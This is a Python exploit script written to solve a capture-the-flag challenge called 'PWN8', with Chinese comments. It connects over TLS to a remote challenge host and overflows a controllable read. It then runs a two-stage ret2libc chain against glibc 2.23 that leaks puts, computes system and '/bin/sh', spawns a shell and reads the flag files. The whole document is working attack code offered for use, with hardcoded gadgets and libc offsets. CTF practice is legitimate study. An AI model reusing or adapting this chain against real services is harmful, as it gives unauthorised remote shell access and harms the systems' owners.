#!/usr/bin/env python3
# PWN8 远程打靶 —— 宿主机直连（标准库），可控 read 溢出 + ret2libc (glibc 2.23)
import socket, ssl, time, struct, sys

host = "ho5n5qjaqorv57odv4ewi3iweu.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

pop_rdi  = 0x400793
ret      = 0x400509
main     = 0x40070b
puts_plt = 0x400520
puts_got = 0x601018

PUTS_OFF   = 0x6f6a0   # glibc 2.23
SYSTEM_OFF = 0x453a0
BINSH_OFF  = 0x18ce57

def p64(x): return struct.pack("<Q", x)
def u64(b):  return struct.unpack("<Q", b.ljust(8, b"\x00"))[0]

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)

def recvuntil(s, marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

def recvn(s, n, timeout=8):
    data = b""
    s.settimeout(timeout)
    while len(data) < n:
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

def overflow(s, chain):
    recvuntil(s, b"input No.1:\n")
    s.sendall(b"A" * 88 + p64(0x200))       # 覆盖 nbytes 为 0x200
    recvuntil(s, b"input No.2:\n")
    s.sendall(b"A" * 184 + chain)           # 溢出 buf_1 -> return addr

s = connect()

# stage 1: leak puts
overflow(s, p64(pop_rdi) + p64(puts_got) + p64(puts_plt) + p64(main))
leak = u64(recvn(s, 6))
libc_base = leak - PUTS_OFF
system = libc_base + SYSTEM_OFF
binsh = libc_base + BINSH_OFF
print("[+] puts =", hex(leak), "libc =", hex(libc_base), "system =", hex(system))

# stage 2: ret2libc
overflow(s, p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system))
time.sleep(0.5)
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
